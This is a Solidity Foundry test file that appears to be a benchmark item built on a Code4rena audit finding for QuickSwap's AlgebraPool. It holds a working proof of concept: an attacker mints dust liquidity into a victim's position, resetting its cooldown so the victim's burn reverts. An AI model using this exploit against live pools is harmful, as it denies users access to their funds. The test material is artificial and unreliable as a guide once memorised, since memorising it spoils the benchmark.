// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-09-quickswap__H1
// Bug: AlgebraPool.mint() has no access control on `recipient`, allowing any caller to mint dust liquidity into a victim's position and reset `lastLiquidityAddTimestamp`.
// Test: After victim's liquidity cooldown expires, an unauthorized caller mints to victim's position, resetting `lastLiquidityAddTimestamp` and causing victim's `burn()` to revert.

pragma solidity =0.7.6;
pragma abicoder v2;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-09-quickswap/H1_AlgebraPool.sol";

contract MockERC20 {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockFactory {
    address public owner;
    address public vaultAddress;

    constructor(address _owner) {
        owner = _owner;
        vaultAddress = _owner;
    }
}

contract MockDataStorage {
    function initialize(uint32, int24) external {}

    function getFee(uint32, int24, uint16, uint128) external pure returns (uint16) {
        return 100;
    }

    function write(uint16 index, uint32, int24, uint128, uint128) external pure returns (uint16) {
        return index;
    }

    function getSingleTimepoint(uint32, uint32, int24, uint16, uint128)
        external
        pure
        returns (int56, uint160, uint160, uint256)
    {
        return (0, 0, 0, 0);
    }
}

contract MockDeployer {
    address private _dataStorage;
    address private _factory;
    address private _token0;
    address private _token1;

    function deployPool(
        address dataStorage,
        address factory,
        address token0,
        address token1
    ) external returns (AlgebraPool pool) {
        _dataStorage = dataStorage;
        _factory = factory;
        _token0 = token0;
        _token1 = token1;
        pool = new AlgebraPool();
    }

    function parameters() external view returns (address, address, address, address) {
        return (_dataStorage, _factory, _token0, _token1);
    }
}

contract PoolHelper is IAlgebraMintCallback {
    MockERC20 public token0;
    MockERC20 public token1;

    constructor(MockERC20 _token0, MockERC20 _token1) {
        token0 = _token0;
        token1 = _token1;
    }

    function doMint(
        AlgebraPool pool,
        address recipient,
        int24 bottomTick,
        int24 topTick,
        uint128 liquidityDesired
    ) external {
        pool.mint(address(this), recipient, bottomTick, topTick, liquidityDesired, "");
    }

    function algebraMintCallback(uint256 amount0Owed, uint256 amount1Owed, bytes calldata) external override {
        if (amount0Owed > 0) token0.transfer(msg.sender, amount0Owed);
        if (amount1Owed > 0) token1.transfer(msg.sender, amount1Owed);
    }
}

contract AlgebraPool_poc is Test {
    MockERC20 public token0;
    MockERC20 public token1;
    MockFactory public mockFactory;
    MockDataStorage public mockStorage;
    MockDeployer public deployer;
    AlgebraPool public pool;

    PoolHelper public victim;
    PoolHelper public attacker;

    function setUp() public {
        vm.warp(10000);
        token0 = new MockERC20();
        token1 = new MockERC20();
        mockFactory = new MockFactory(address(this));
        mockStorage = new MockDataStorage();
        deployer = new MockDeployer();

        pool = deployer.deployPool(address(mockStorage), address(mockFactory), address(token0), address(token1));
        pool.initialize(uint160(1) << 96);
        pool.setLiquidityCooldown(3600);

        victim = new PoolHelper(token0, token1);
        attacker = new PoolHelper(token0, token1);

        token0.mint(address(victim), 1e18);
        token1.mint(address(victim), 1e18);
        token0.mint(address(attacker), 1e18);
        token1.mint(address(attacker), 1e18);
    }

    function test_mint_resetsVictimCooldownAndDosBurn() public {
        // Victim provides liquidity
        victim.doMint(pool, address(victim), -60, 60, 1e12);

        // Cooldown expires; victim would be able to burn now
        vm.warp(block.timestamp + 3601);

        // Unauthorized attacker mints dust liquidity to victim's position
        vm.prank(address(0xBEEF));
        attacker.doMint(pool, address(victim), -60, 60, 1000);

        // Verify victim's position lastLiquidityAddTimestamp was reset to current block.timestamp
        address v = address(victim);
        int24 b = -60;
        int24 t = 60;
        bytes32 key;
        assembly {
            key := or(shl(24, or(shl(24, v), and(b, 0xFFFFFF))), and(t, 0xFFFFFF))
        }
        (, uint32 lastAddTs, , , , ) = pool.positions(key);
        assertEq(uint256(lastAddTs), block.timestamp, "lastLiquidityAddTimestamp should be reset");

        // Victim's burn now reverts due to cooldown
        vm.prank(address(victim));
        vm.expectRevert();
        pool.burn(-60, 60, 1e12);
    }
}
